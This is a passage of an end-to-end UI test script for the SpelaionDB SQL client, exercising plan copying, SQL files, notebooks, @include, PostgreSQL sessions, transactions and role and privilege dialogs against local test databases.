    const assistantText = assistant.getByLabel("Text to copy", { exact: true });
    await assistantText.waitFor();
    // The core replaced the statement's literals: the text says so and holds none of them.
    let shown = await assistantText.innerText();
    assert.match(shown, /^Execution plan from SpelaionDB: SQLite, estimated/);
    assert.match(shown, /where c\.country = \? and o\.total > \?/);
    assert.doesNotMatch(shown, /smoke_secret_value|4242/);
    await assistant.getByRole("status").filter({ hasText: /\d+(\.\d+)? (B|KB), \d+ steps/ }).waitFor();
    // Copy puts exactly the text shown on the clipboard; nothing else leaves the app.
    const before = await page.evaluate(() => window.__copied.length);
    await assistant.getByRole("button", { name: "Copy", exact: true }).click();
    assert.equal((await copied(before + 1)).trimEnd(), shown.trimEnd());
    await assistant.getByRole("button", { name: "Copied", exact: true }).waitFor();
    // Keeping the literals asks the core again, and the text shows them as written.
    await assistant.getByLabel("Keep literals", { exact: false }).check();
    await assistantText.filter({ hasText: "smoke_secret_value" }).waitFor();
    shown = await assistantText.innerText();
    assert.match(shown, /'smoke_secret_value' and o\.total > 4242\.5/);
    await shot("05i-plan-copy-for-assistant");
    await page.keyboard.press("Escape");
    await assistant.waitFor({ state: "detached" });
    // The palette offers the action while the tab shows a plan, and opens the same dialog.
    await page.keyboard.press("Control+Shift+P");
    const palette = page.getByRole("dialog", { name: "Command palette" });
    await palette.getByRole("combobox").fill("copy for an assistant");
    await palette.locator('[data-command="plan.copyForAssistant"]').click();
    await palette.waitFor({ state: "detached" });
    await assistant.getByLabel("Text to copy", { exact: true }).filter({ hasText: "where c.country = ?" }).waitFor();
    await assistant.getByRole("button", { name: "Close", exact: true }).click();
    await assistant.waitFor({ state: "detached" });
    await planView.getByRole("button", { name: "Back to results", exact: true }).click();
    await planView.waitFor({ state: "detached" });
  }

  // Needs (e2e/steps.mjs): finds big_orders in the catalog the explorer steps loaded.
  step("copy to another connection: into its own SQLite file it is refused before anything runs, saying what to do instead (ADR-069)", { needs: ["windows: a tab's results in their own window without running the query again, and a connection in its own window whose closing leaves the main window's sessions (SDB-30)"] });
  {
    await page.keyboard.press("Control+Shift+P");
    await paletteBox.fill("ord");
    await paletteResults.locator(".palette-item", { hasText: "big_orders" }).waitFor();
    await page.keyboard.press("Enter");
    await paletteBox.fill("copy to another");
    assert.equal((await paletteLabels())[0], "Copy to another connection…");
    await page.keyboard.press("Enter");
    const copyDialog = page.getByRole("dialog", { name: /^Copy main\.orders from / });
    await copyDialog.waitFor();
    const connection = copyDialog.getByLabel("Connection");
    const shop = await connection.locator("option", { hasText: "Shop" }).first().getAttribute("value");
    await connection.selectOption(shop);
    // A <select> inside its <label> takes its options' text into its name ("…a new table"): by role.
    await copyDialog.getByRole("textbox", { name: "New table", exact: true }).fill("orders_copy_smoke");
    await copyDialog.getByRole("button", { name: "Next", exact: true }).click();
    // The copy reads the source while it writes the target, and one file cannot do both.
    await copyDialog.getByRole("alert").filter({ hasText: "the source and the target are the same database file" }).waitFor();
    assert.ok(await copyDialog.getByRole("button", { name: "Copy", exact: true }).isDisabled());
    await shot("sdb-35-copy-same-file");
    await copyDialog.getByRole("button", { name: "Back", exact: true }).click();
    await copyDialog.getByRole("button", { name: "Close", exact: true }).click();
    await copyDialog.waitFor({ state: "detached" });
  }

  step("SQL files: Ctrl+O opens one, the unsaved marker, Ctrl+S keeps its encoding and line endings, a change on disk asks, save as, closing asks, recent files");
  {
    const sqlDir = join(userDir, "sql files");
    mkdirSync(sqlDir, { recursive: true });
    const reportPath = join(sqlDir, "report.sql");
    // UTF-8 with a byte order mark and Windows line endings: both kept when saved.
    writeFileSync(reportPath, "﻿select 'file_marker' as f;\r\nselect 2;\r\n");
    const fileTab = (name) => page.locator(".tabbar .tab").filter({ has: page.locator(".tab-label", { hasText: new RegExp(`^${name.replace(".", "\\.")}$`) }) });
    const shownPanel = page.locator(".tab-panel:not([hidden])");
    const editorLines = async () => (await shownPanel.locator(".cm-line").evaluateAll((lines) => lines.map((l) => l.textContent))).join("\n");
    // The native open dialog cannot be driven: src/dialogs.ts takes this path instead.
    await page.evaluate((path) => { window.__spelaionOpenPath = path; }, reportPath);
    await page.keyboard.press("Control+o");
    await fileTab("report.sql").waitFor();
    assert.equal(await editorLines(), "select 'file_marker' as f;\nselect 2;\n");
    assert.equal(await fileTab("report.sql").locator(".tab-unsaved").count(), 0);
    // Opening it again shows the same tab.
    await page.keyboard.press("Control+o");
    await page.waitForTimeout(300);
    assert.equal(await fileTab("report.sql").count(), 1);
    await shownPanel.locator(".cm-content").click();
    await page.keyboard.press("Control+End");
    await page.keyboard.insertText("-- edited");
    await fileTab("report.sql").locator(".tab-unsaved").waitFor();
    await shot("05i-sql-file-unsaved");
    await page.keyboard.press("Control+s");
    await fileTab("report.sql").locator(".tab-unsaved").waitFor({ state: "detached" });
    assert.equal(readFileSync(reportPath, "utf8"), "﻿select 'file_marker' as f;\r\nselect 2;\r\n-- edited");
    // Someone changes the file: saving over it asks; reloading takes theirs.
    writeFileSync(reportPath, "select 'theirs';\n");
    await page.keyboard.insertText(" again");
    await fileTab("report.sql").locator(".tab-unsaved").waitFor();
    await page.keyboard.press("Control+s");
    const changed = page.getByRole("dialog", { name: "report.sql changed on disk" });
    await changed.waitFor();
    await shot("05j-sql-file-changed-on-disk");
    await changed.getByRole("button", { name: "Reload from disk" }).click();
    await changed.waitFor({ state: "detached" });
    await fileTab("report.sql").locator(".tab-unsaved").waitFor({ state: "detached" });
    assert.equal(await editorLines(), "select 'theirs';\n");
    assert.equal(readFileSync(reportPath, "utf8"), "select 'theirs';\n");
    // Save as (Ctrl+Shift+S): the tab now shows the new file, written in the old one's format.
    const copyPath = join(sqlDir, "copy.sql");
    await page.evaluate((path) => { window.__spelaionSavePath = path; }, copyPath);
    await shownPanel.locator(".cm-content").click();
    await page.keyboard.press("Control+Shift+S");
    await fileTab("copy.sql").waitFor();
    assert.equal(await fileTab("report.sql").count(), 0);
    assert.equal(readFileSync(copyPath, "utf8"), "select 'theirs';\n");
    // A console saved as a file becomes a file tab.
    const consolePath = join(sqlDir, "console.sql");
    await page.keyboard.press("Control+t");
    await shownPanel.locator(".cm-content").click();
    await page.keyboard.insertText("select 'from_console';\nselect 3;");
    await page.evaluate((path) => { window.__spelaionSavePath = path; }, consolePath);
    await page.keyboard.press("Control+Shift+S");
    await fileTab("console.sql").waitFor();
    // A new file: UTF-8 without a BOM, the platform's line break.
    assert.equal(readFileSync(consolePath, "utf8"), process.platform === "win32" ? "select 'from_console';\r\nselect 3;" : "select 'from_console';\nselect 3;");
    await page.evaluate(() => { delete window.__spelaionSavePath; delete window.__spelaionOpenPath; });
    // Closing a file tab with unsaved changes asks: Cancel keeps it, Don't save closes it.
    await shownPanel.locator(".cm-content").click();
    await page.keyboard.press("Control+End");
    await page.keyboard.insertText(" -- not kept");
    await page.keyboard.press("Control+w");
    const unsaved = page.getByRole("dialog", { name: "Save the changes to console.sql?" });
    await unsaved.waitFor();
    await shot("05k-sql-file-close-unsaved");
    await unsaved.getByRole("button", { name: "Cancel", exact: true }).click();
    await unsaved.waitFor({ state: "detached" });
    assert.equal(await fileTab("console.sql").count(), 1);
    await page.keyboard.press("Control+w");
    await unsaved.getByRole("button", { name: "Don't save" }).click();
    await fileTab("console.sql").waitFor({ state: "detached" });
    assert.ok(!readFileSync(consolePath, "utf8").includes("not kept"));
    // Reopening the closed tab brings it back as it was closed: unsaved changes included.
    await page.keyboard.press("Control+Shift+T");
    await fileTab("console.sql").locator(".tab-unsaved").waitFor();
    await page.keyboard.press("Control+w");
    await unsaved.getByRole("button", { name: "Don't save" }).click();
    await fileTab("console.sql").waitFor({ state: "detached" });
    // Recent files: newest first, from the tab bar's file button; one already open shows its tab.
    await page.getByRole("button", { name: "Open a file or a recent one" }).click();
    const fileMenu = page.getByRole("menu", { name: "Open a file or a recent one" });
    await fileMenu.getByRole("menuitem", { name: /^console\.sql/ }).waitFor();
    const recentNames = await fileMenu.locator(".recent-file button[role=menuitem] > span:first-child").allInnerTexts();
    assert.deepEqual(recentNames.slice(0, 3), ["console.sql", "copy.sql", "report.sql"]);
    await shot("05l-recent-files");
    await fileMenu.getByRole("menuitem", { name: /^copy\.sql/ }).click();
    await page.locator(".tabbar .tab.active .tab-label", { hasText: "copy.sql" }).waitFor();
    await page.getByRole("button", { name: "Open a file or a recent one" }).click();
    await fileMenu.getByRole("menuitem", { name: /^report\.sql/ }).click();
    await fileTab("report.sql").waitFor();
    assert.equal(await editorLines(), "select 'theirs';\n");
    // Both saved: closing them asks nothing.
    await page.keyboard.press("Control+w");
    await fileTab("report.sql").waitFor({ state: "detached" });
    await fileTab("copy.sql").click();
    await page.keyboard.press("Control+w");
    await fileTab("copy.sql").waitFor({ state: "detached" });
  }

  step("SQL notebooks (ADR-087): a cell referencing another runs as a CTE, Run all stops at an error and sums up, saved, reopened without running, exported as HTML");
  {
    const notebookDir = join(userDir, "notebooks");
    mkdirSync(notebookDir, { recursive: true });
    const notebookPath = join(notebookDir, "orders.md");
    const htmlPath = join(notebookDir, "orders.html");
    const notebookLabel = page.locator(".tabbar .tab .tab-label", { hasText: /^orders\.md$/ });
    // A query on Shop first: a new notebook takes the active tab's connection, unconnected.
    await newQuery("Shop (SQLite)", "select 1;");
    await page.getByRole("button", { name: "Open a file or a recent one" }).click();
    await page.getByRole("menu", { name: "Open a file or a recent one" }).getByRole("menuitem", { name: "New notebook" }).click();
    const notebook = page.locator(".tab-panel:not([hidden]) .notebook-tab");
    await notebook.waitFor();
    assert.equal(await notebook.locator(".status-connected").count(), 0, "a new notebook connects only when a cell runs");
    // One plain object panel (ADR-100, point 2): the object bar (the connection's picker, the
    // notebook, the session's state, its tools at the right), then the cells.
    await assertPlainObjectPanel(notebook, { connection: "Shop (SQLite)", last: "notebook-cells" });
    await notebook.locator(".object-bar .object-source select").waitFor();
    await notebook.getByRole("toolbar", { name: "Notebook tools", exact: true }).getByRole("button", { name: "Run all", exact: true }).waitFor();
    const cell = (name) => notebook.locator(`section.notebook-cell[data-cell="${name}"]`);
    await cell("cell_1").locator(".cm-content").click();
    await page.keyboard.insertText("select id, total from orders where total > 100");
    // A Markdown cell: drawn by the core's blocks, its raw HTML shown as text.
    await notebook.getByRole("button", { name: "Add a Markdown cell at the end" }).click();
    await notebook.getByLabel("Markdown text").fill("# Big orders\n\nThe **largest** ones, see <b>notes</b>.");
    await notebook.getByRole("button", { name: "Done", exact: true }).click();
    await notebook.locator(".notebook-markdown h1", { hasText: "Big orders" }).waitFor();
    assert.equal(await notebook.locator(".notebook-markdown b").count(), 0);
    assert.match(await notebook.locator(".notebook-markdown").innerText(), /<b>notes<\/b>/);
    // A SQL cell that references the first: the core runs cell_1's SQL inside it, as a CTE.
    await notebook.getByRole("button", { name: "Add a SQL cell at the end" }).click();
    await cell("cell_2").locator(".cm-content").click();
    await page.keyboard.insertText("select count(*) as n from {{cell_1}}");
    await cell("cell_2").getByText("Uses cell_1").waitFor();
    await page.keyboard.press("Control+Enter");
    await cell("cell_2").locator(".notebook-result .statusline", { hasText: "1 row" }).waitFor();
    assert.equal(await cell("cell_1").locator(".notebook-output").count(), 0, "running cell_2 shows no result in cell_1");
    await cell("cell_2").getByRole("button", { name: "Cell actions" }).click();
    await page.getByRole("menu", { name: "Cell actions" }).getByRole("menuitem", { name: "Show the SQL that runs" }).click();
    await cell("cell_2").locator(".notebook-expanded pre", { hasText: /WITH "?cell_1"? AS \(/ }).waitFor();
    // Run all: every SQL cell from the top, then a summary.
    await notebook.getByRole("button", { name: "Run all", exact: true }).click();
    await notebook.locator(".notebook-summary", { hasText: "Ran 2 of 2 SQL cells" }).waitFor();
    await cell("cell_1").locator(".notebook-result .statusline", { hasText: /\d rows?/ }).waitFor();
    await cell("cell_1").getByRole("button", { name: "Show as a chart" }).click();
    await cell("cell_1").locator(".notebook-chart svg.chart-svg").waitFor();
    await shot("sdb-36-notebook");
    // The summary is a row of the panel, not a banner.
    assert.equal(await notebook.locator(".object-panel > .object-row.notebook-summary").count(), 1);
    await setTheme("dark", "dark");
    await shot("sdb-615-notebook-dark");
    await setTheme("light", "light");
    // A cell that fails stops Run all, and the summary says where and why.
    await notebook.getByRole("button", { name: "Add a SQL cell at the end" }).click();
    await cell("cell_3").locator(".cm-content").click();
    await page.keyboard.insertText("select * from no_such_notebook_table");
    await notebook.getByRole("button", { name: "Run all", exact: true }).click();
    await notebook.locator(".notebook-summary", { hasText: /Stopped at cell_3 .*no such table/ }).waitFor();
    await shot("sdb-36-notebook-stopped");
    await cell("cell_3").getByRole("button", { name: "Cell actions" }).click();
    await page.getByRole("menu", { name: "Cell actions" }).getByRole("menuitem", { name: "Delete cell" }).click();
    const deleting = page.getByRole("dialog", { name: "Delete cell?" });
    await deleting.getByRole("button", { name: "Delete cell" }).click();
    await cell("cell_3").waitFor({ state: "detached" });
    // Saved as a Markdown file with the cells and no results; Ctrl+S asks where the first time.
    await page.evaluate((path) => { window.__spelaionSavePath = path; }, notebookPath);
    await cell("cell_2").locator(".cm-content").click();
    await page.keyboard.press("Control+s");
    await notebookLabel.waitFor();
    const saved = readFileSync(notebookPath, "utf8");
    assert.match(saved, /^---\r?\nspelaion-notebook: 1\r?\nconnection: /);
    assert.match(saved, /```sql cell=cell_2\r?\nselect count\(\*\) as n from \{\{cell_1\}\}\r?\n```/);
    assert.match(saved, /# Big orders/);
    assert.ok(!saved.includes("no_such_notebook_table"), "the deleted cell is not saved");
    // Export as HTML: the results on screen, the chart as an image, no script, nothing linked.
    await page.evaluate((path) => { window.__spelaionSavePath = path; }, htmlPath);
    await notebook.getByRole("button", { name: "Export as HTML…" }).click();
    await notebook.getByText(/^Exported to /).waitFor();
    const html = readFileSync(htmlPath, "utf8");
    assert.match(html, /Content-Security-Policy/);
    assert.match(html, /<h1>Big orders<\/h1>/);
    assert.match(html, /&lt;b&gt;notes&lt;\/b&gt;/);
    assert.match(html, /data:image\/svg\+xml;base64,/);
    assert.ok(!/<script/i.test(html), "the export has no script");
    await page.evaluate(() => { delete window.__spelaionSavePath; });
    // Closed and opened again: its cells come back, nothing runs and nothing connects.
    await page.keyboard.press("Control+w");
    await notebookLabel.waitFor({ state: "detached" });
    await page.evaluate((path) => { window.__spelaionOpenPath = path; }, notebookPath);
    await page.keyboard.press("Control+o");
    await notebookLabel.waitFor();
    await cell("cell_2").waitFor();
    assert.equal(await notebook.locator(".notebook-output").count(), 0, "a reopened notebook shows no result");
    assert.equal(await notebook.locator(".status-connected").count(), 0, "a reopened notebook is not connected");
    await shot("sdb-36-notebook-reopened");
    await page.evaluate(() => { delete window.__spelaionOpenPath; });
    await page.keyboard.press("Control+w");
    await notebookLabel.waitFor({ state: "detached" });
    // The query tab on Shop that the notebook took its connection from.
    await page.keyboard.press("Control+w");
  }

  step("@include (ADR-078): a file tab runs another file of its folder in place, named in the Messages tab; a console refuses it");
  {
    const includeDir = join(userDir, "include files");
    mkdirSync(join(includeDir, "parts"), { recursive: true });
    const mainPath = join(includeDir, "main.sql");
    writeFileSync(join(includeDir, "parts", "count.sql"), "@echo counting orders\nselect count(*) as included_n from orders;\n");
    // After a `;` on its line, `@set` takes the rest of the line as its value (ADR-110): the run
    // says so, and `select 'never'` does not run (SDB-668).
    writeFileSync(mainPath, "@include parts/count.sql\nselect 'after_include' as a; @set x = 1; select 'never';\n");
    // A console has no folder to include from: refused before anything runs.
    const consoleTab = await newQuery("Shop (SQLite)", "@include parts/count.sql");
    await run(consoleTab);
    await consoleTab.locator(".messages", { hasText: "@include runs only in a file tab" }).waitFor();
    // The file tab takes the console's connection; its run includes parts/count.sql.
    await page.evaluate((path) => { window.__spelaionOpenPath = path; }, mainPath);
    await page.keyboard.press("Control+o");
    const mainLabel = page.locator(".tabbar .tab .tab-label", { hasText: /^main\.sql$/ });
    await mainLabel.waitFor();
    await page.evaluate(() => { delete window.__spelaionOpenPath; });
    const filePanel = page.locator(".tab-panel:not([hidden])");
    await run(filePanel);
    await filePanel.locator(".result-tab-list").getByRole("button", { name: /^Messages/ }).click();
    const messages = filePanel.locator(".messages");
    await messages.getByText("Running parts/count.sql", { exact: true }).waitFor();
    await messages.getByText("counting orders", { exact: true }).waitFor();
    await messages.getByText(/^Statement 2:/).waitFor();
    await messages.getByText(/^@set x: the value holds a ";"/).waitFor();
    assert.equal(await messages.getByText(/^Statement 3:/).count(), 0, "SQL after the @set's ; ran");
    await shot("sdb-468-include");
    await page.keyboard.press("Control+w");
    await mainLabel.waitFor({ state: "detached" });
    await page.keyboard.press("Control+w");
  }

  step("direct PostgreSQL: password asked in a dialog");
  panel = await newQuery(
    "Postgres (Docker)",
    "select id, txt, ts, amount, flag, maybe_null, uid, doc\nfrom big\norder by id\nlimit 1000;",
  );
  await run(panel);
  await page.getByRole("dialog").getByText("Password for Postgres (Docker)").waitFor();
  // A wrong password first: it is asked again showing the reason.
  await page.getByLabel("Password", { exact: true }).fill("wrong");
  await page.getByRole("button", { name: "Connect", exact: true }).click();
  await page.getByRole("dialog").getByText("password authentication failed").waitFor();
  await shot("06-wrong-password");
  await page.getByLabel("Password", { exact: true }).fill("spelaion");
  await page.getByRole("button", { name: "Connect", exact: true }).click();
  await panel.locator(ROWS, { hasText: "1,000 rows" }).waitFor();
  await shot("07-postgres");

  // Needs (e2e/steps.mjs): on the PostgreSQL tab the step before opened.
  step("PostgreSQL visual plan: actual core tree, graph, raw output and execution warning", { needs: ["direct PostgreSQL: password asked in a dialog"] });
  await replaceQuery(panel, "select 1 as plan_smoke_value;");
  await panel.getByRole("button", { name: "Explain query", exact: true }).click();
  const planView = panel.getByRole("region", { name: "Execution plan", exact: true });
  await planView.getByText("Estimates only", { exact: false }).waitFor();
  await planView.getByRole("button", { name: "Tree & table", exact: true }).click();
  await planView.locator('.plan-table [data-node-id="0"]').waitFor();
  assert.match(await planView.locator(".plan-table").innerText(), /Result/);
  await planView.getByRole("button", { name: "Graph", exact: true }).click();
  await planView.locator('.plan-graph-node[data-node-id="0"]').waitFor();
  await planView.getByRole("button", { name: "Raw output", exact: true }).click();
  await planView.locator(".plan-raw pre").filter({ hasText: '"Node Type": "Result"' }).waitFor();
  await planView.getByLabel("ANALYZE", { exact: true }).check();
  await planView.getByRole("button", { name: "Explain query", exact: true }).click();
  await page.getByRole("dialog").getByText("ANALYZE executes your query", { exact: true }).waitFor();
  await page.getByRole("dialog").getByRole("button", { name: "Execute and analyze", exact: true }).click();
  await planView.getByText("Actual execution", { exact: false }).waitFor();
  await shot("07-plan-overview");
  await planView.getByRole("button", { name: "Back to results", exact: true }).click();
  await planView.waitFor({ state: "detached" });

  // Needs (e2e/steps.mjs): on the PostgreSQL tab the direct PostgreSQL step opened.
  step("a session the server ended: shown as lost, nothing re-run, reconnected on a click", { needs: ["direct PostgreSQL: password asked in a dialog"] });
  await replaceQuery(panel, "select pg_terminate_backend(pg_backend_pid());");
  await run(panel);
  const lost = panel.locator(".status-lost");
  await lost.waitFor();
  assert.match(await lost.innerText(), /Connection lost/);
  // The session is marked lost (its own event) as soon as the statement fails, before the run's
  // last events arrive, and Run does nothing while a run is still going (SDB-82): the run's
  // time shows in the results' header once it has ended (SDB-591).
  await panel.locator(RUN_TIME, { hasText: /\d ms/ }).waitFor();
  // Its result had started (its column arrived) before the statement failed: once the run has
  // ended it is not "(loading)" any more (SDB-275).
  assert.doesNotMatch(await panel.locator(".result-tabs").innerText(), /loading/);
  // Running again does not reconnect on its own: it says why.
  await replaceQuery(panel, "select 'after reconnect' as marker;");
  await run(panel);
  await panel.getByText("The connection was lost", { exact: false }).first().waitFor();
  assert.equal(await panel.locator(".status-lost").count(), 1);
  await shot("07a-connection-lost");
  await lost.getByRole("button", { name: "Reconnect" }).click();
  // The prompted password lived with the lost session: it is asked again.
  const passwordDialog = page.getByRole("dialog").getByText("Password for Postgres (Docker)");
  await passwordDialog.waitFor();
  await page.getByLabel("Password", { exact: true }).fill("spelaion");
  await page.getByRole("button", { name: "Connect", exact: true }).click();
  await panel.locator(".status-connected").waitFor();
  await panel.getByText("Reconnected. Nothing was run again.", { exact: true }).waitFor();
  await run(panel);
  await panel.locator(ROWS, { hasText: "1 row" }).waitFor();

  // Needs (e2e/steps.mjs): on the PostgreSQL tab the direct PostgreSQL step opened.
  step("transactions: auto-commit off, the TX badge, Rollback and Commit, and closing asks first", { needs: ["direct PostgreSQL: password asked in a dialog"] });
  // ADR-031: the core keeps the tab's transaction; the toolbar and the tab only show it.
  const autoCommit = panel.locator(".transaction-controls").getByRole("checkbox", { name: "Auto-commit" });
  assert.ok(await autoCommit.isChecked());
  await replaceQuery(panel, "create temp table tx_smoke (id int);");
  await run(panel);
  await panel.getByText("Statement 1: OK", { exact: false }).first().waitFor();
  assert.equal(await panel.locator(".tx-badge").count(), 0, "auto-commit leaves no transaction open");
  // The switch shows what the core answers, so it changes once the core has done it.
  await autoCommit.click();
  await panel.locator(".transaction-controls input[type=checkbox]:not(:checked)").waitFor();
  await panel.getByRole("button", { name: "Commit", exact: true }).waitFor();
  await replaceQuery(panel, "insert into tx_smoke values (1);\ninsert into tx_smoke values (2);");
  await run(panel);
  await panel.locator(".tx-badge", { hasText: "TX open · 2" }).waitFor();
  await page.locator(".tabbar .tab.active .tab-tx").waitFor();
  // Auto-commit cannot come back on while the transaction is open: commit or roll back first.
  assert.ok(await autoCommit.isDisabled());
  await shot("07b-transaction-open");
  await panel.getByRole("button", { name: "Rollback", exact: true }).click();
  await panel.getByText("Transaction rolled back.", { exact: false }).waitFor();
  await panel.locator(".tx-badge").waitFor({ state: "detached" });
  assert.equal(await page.locator(".tabbar .tab.active .tab-tx").count(), 0);
  await replaceQuery(panel, "insert into tx_smoke values (3);");
  await run(panel);
  await panel.locator(".tx-badge", { hasText: "TX open · 1" }).waitFor();
  await panel.getByRole("button", { name: "Commit", exact: true }).click();
  await panel.getByText("Transaction committed.", { exact: false }).waitFor();
  await panel.locator(".tx-badge").waitFor({ state: "detached" });
  // Closing the tab with a transaction open asks first; Cancel keeps it.
  await replaceQuery(panel, "delete from tx_smoke where id = 3;");
  await run(panel);
  await panel.locator(".tx-badge", { hasText: "TX open · 1" }).waitFor();
  // The badge comes with the statement's transaction state, before the run is marked finished:
  // the run's duration shows once it is (SDB-253). The dialog lists the tab once either way.
  await panel.locator(RUN_TIME, { hasText: /\d ms/ }).waitFor();
  await page.locator(".tabbar .tab.active .close").click();
  const closeOpen = page.getByRole("dialog", { name: "Close with an open transaction?" });
  await closeOpen.getByText("the server rolls back what was not committed", { exact: false }).waitFor();
  assert.equal(await closeOpen.locator(".risk-list li").count(), 1);
  await shot("07c-close-open-transaction");
  // Cancel has the focus: a reflex Enter keeps the tab.
  await page.keyboard.press("Enter");
  await closeOpen.waitFor({ state: "detached" });
  await panel.locator(".tx-badge").waitFor();
  // Switching the tab's connection asks too.
  await panel.locator(".toolbar select").first().selectOption({ label: "Shop (SQLite) (sqlite)" });
  const switchOpen = page.getByRole("dialog", { name: "Disconnect with an open transaction?" });
  await switchOpen.getByRole("button", { name: "Cancel", exact: true }).click();
  await switchOpen.waitFor({ state: "detached" });
  await panel.locator(".tx-badge").waitFor();
  // A session lost with a transaction open says so; nothing reconnects or re-runs.
  await replaceQuery(panel, "select pg_terminate_backend(pg_backend_pid());");
  await run(panel);
  const lostOpen = panel.locator(".status-lost");
  await lostOpen.getByText("A transaction was open", { exact: false }).waitFor();
  assert.equal(await page.locator(".tabbar .tab.active .tab-tx").count(), 0);
  await shot("07d-lost-with-transaction");
  await lostOpen.getByRole("button", { name: "Reconnect" }).click();
  await page.getByRole("dialog").getByText("Password for Postgres (Docker)").waitFor();
  await page.getByLabel("Password", { exact: true }).fill("spelaion");
  await page.getByRole("button", { name: "Connect", exact: true }).click();
  await panel.locator(".status-connected").waitFor();
  // A new session starts from its type's default: auto-commit.
  await autoCommit.waitFor();
  assert.ok(await autoCommit.isChecked());

  step("accounts: a new role with its password masked, locked and dropped from the explorer");
  // ADR-048. The core writes the SQL with '***' in place of the password; it runs as shown.
  {
    await page.locator('.connection-row:has-text("Postgres (Docker)") .twisty').click();
    await page.getByRole("dialog").getByText("Password for Postgres (Docker)").waitFor();
    await page.getByLabel("Password", { exact: true }).fill("spelaion");
    await page.getByRole("button", { name: "Connect", exact: true }).click();
    const pgNode = page.locator('.node:has(> .connection-row:has-text("Postgres (Docker)"))');
    const rolesFolder = pgNode.getByRole("button", { name: "Expand or collapse Roles", exact: true });
    await rolesFolder.click({ button: "right" });
    await page.getByRole("menuitem", { name: "New role…" }).click();
    const newRole = page.getByRole("dialog", { name: "New role" });
    await newRole.getByLabel("Name", { exact: true }).fill("smoke_account");
    await newRole.getByLabel("Password", { exact: true }).fill("Smoke'secret-1");
    await newRole.getByLabel("Repeat the password", { exact: true }).fill("Smoke'secret-2");
    await newRole.getByText("The passwords do not match", { exact: false }).waitFor();
    assert.ok(await newRole.getByRole("button", { name: "Create", exact: true }).isDisabled());
    await newRole.getByLabel("Repeat the password", { exact: true }).fill("Smoke'secret-1");
    await newRole.getByLabel("Can create databases").check();
    await newRole.getByLabel("SQL that will run").filter({ hasText: "CREATE ROLE smoke_account WITH LOGIN CREATEDB PASSWORD '***';" }).waitFor();
    assert.ok(!(await newRole.innerText()).includes("Smoke'secret"), "the dialog never shows the password");
    // A script that sets a password cannot be opened in the editor.
    assert.equal(await newRole.getByRole("button", { name: "Open in editor" }).count(), 0);
    await shot("sdb-25-new-role");
    await darkShot("sdb-25-new-role-dark");
    await newRole.getByRole("button", { name: "Create", exact: true }).click();
    await newRole.waitFor({ state: "detached" });
    if ((await rolesFolder.getAttribute("aria-expanded")) !== "true") await rolesFolder.click();
    const roleRow = pgNode.locator(".leaf-row", { hasText: "smoke_account" });
    await roleRow.waitFor();
    await roleRow.click({ button: "right" });
    // The menu stays inside the window, moved up when the row is near the bottom of the explorer.
    {
      const accountMenu = await page.locator(".object-menu").boundingBox();
      const view = await page.evaluate(() => ({ width: window.innerWidth, height: window.innerHeight }));
      assert.ok(
        accountMenu.x >= 0 && accountMenu.y >= 0 && accountMenu.x + accountMenu.width <= view.width && accountMenu.y + accountMenu.height <= view.height,
        `the account menu is inside the window: ${JSON.stringify({ accountMenu, view })}`,
      );
      await shot("sdb-246-account-menu");
      await darkShot("sdb-246-account-menu-dark");
    }
    await page.getByRole("menuitem", { name: "Lock or unlock…" }).click();
    const lockRole = page.getByRole("dialog", { name: "Lock or unlock smoke_account" });
    await lockRole.getByText("It is not locked now.").waitFor();
    await lockRole.getByLabel("SQL that will run").filter({ hasText: "ALTER ROLE smoke_account WITH NOLOGIN;" }).waitFor();
    await shot("sdb-25-lock");
    await lockRole.getByRole("button", { name: "Lock", exact: true }).click();
    await lockRole.waitFor({ state: "detached" });
    await roleRow.click({ button: "right" });
    await page.getByRole("menuitem", { name: "Change password…" }).click();
    const passwordRole = page.getByRole("dialog", { name: "Change the password of smoke_account" });
    await passwordRole.getByLabel("New password", { exact: true }).fill("Smoke-new-2");
    await passwordRole.getByLabel("Repeat the password", { exact: true }).fill("Smoke-new-2");
    await passwordRole.getByLabel("SQL that will run").filter({ hasText: "ALTER ROLE smoke_account WITH PASSWORD '***';" }).waitFor();
    await shot("sdb-25-password");
    await darkShot("sdb-25-password-dark");
    await passwordRole.getByRole("button", { name: "Change password", exact: true }).click();
    await passwordRole.waitFor({ state: "detached" });
    // Privileges: what it has, read by the core; a grant written by the core from the form, and a
    // revoke from the row it shows.
    await roleRow.click({ button: "right" });
    await page.getByRole("menuitem", { name: "Privileges…" }).click();
    const privileges = page.getByRole("dialog", { name: "Privileges of smoke_account" });
    await privileges.getByText("No privileges or roles of its own.").waitFor();
    assert.equal(await privileges.getByLabel("On", { exact: true }).inputValue(), "database");
    await privileges.getByLabel("Database", { exact: true }).fill("spelaion");
    await privileges.getByRole("group", { name: "Privileges" }).getByLabel("CONNECT").check();
    await privileges.getByLabel("SQL that will run").filter({ hasText: "GRANT CONNECT ON DATABASE spelaion TO smoke_account;" }).waitFor();
    await privileges.getByRole("button", { name: "Grant", exact: true }).click();
    await privileges.getByRole("status").filter({ hasText: "Granted." }).waitFor();
    const revokeConnect = privileges.getByRole("button", { name: "Revoke CONNECT on spelaion…" });
    await revokeConnect.waitFor();
    await shot("sdb-25-privileges");
    await darkShot("sdb-25-privileges-dark");
    await revokeConnect.click();
    await privileges.getByLabel("SQL that will run").filter({ hasText: "REVOKE CONNECT ON DATABASE spelaion FROM smoke_account;" }).waitFor();
    await privileges.getByRole("button", { name: "Revoke", exact: true }).click();
    await privileges.getByText("No privileges or roles of its own.").waitFor();
    // Default privileges of tables created later in a schema, revoked from the row, which names
    // the role that creates them.
    await privileges.getByRole("radio", { name: "Grant", exact: true }).check();
    await privileges.getByLabel("On", { exact: true }).selectOption("default_tables");
    await privileges.getByLabel("Schema", { exact: true }).fill("public");
    await privileges.getByRole("group", { name: "Privileges" }).getByLabel("SELECT", { exact: true }).check();
    await privileges.getByLabel("SQL that will run").filter({ hasText: "ALTER DEFAULT PRIVILEGES IN SCHEMA public GRANT SELECT ON TABLES TO smoke_account;" }).waitFor();
    await privileges.getByRole("button", { name: "Grant", exact: true }).click();
    await privileges.getByRole("status").filter({ hasText: "Granted." }).waitFor();
    const revokeDefault = privileges.getByRole("button", { name: "Revoke SELECT on schema public, created by spelaion…" });
    await revokeDefault.waitFor();
    await shot("sdb-229-default-privileges");
    await darkShot("sdb-229-default-privileges-dark");
    await revokeDefault.click();
    await privileges.getByLabel("SQL that will run").filter({ hasText: "ALTER DEFAULT PRIVILEGES FOR ROLE spelaion IN SCHEMA public REVOKE SELECT ON TABLES FROM smoke_account;" }).waitFor();
    await privileges.getByRole("button", { name: "Revoke", exact: true }).click();
    await privileges.getByText("No privileges or roles of its own.").waitFor();
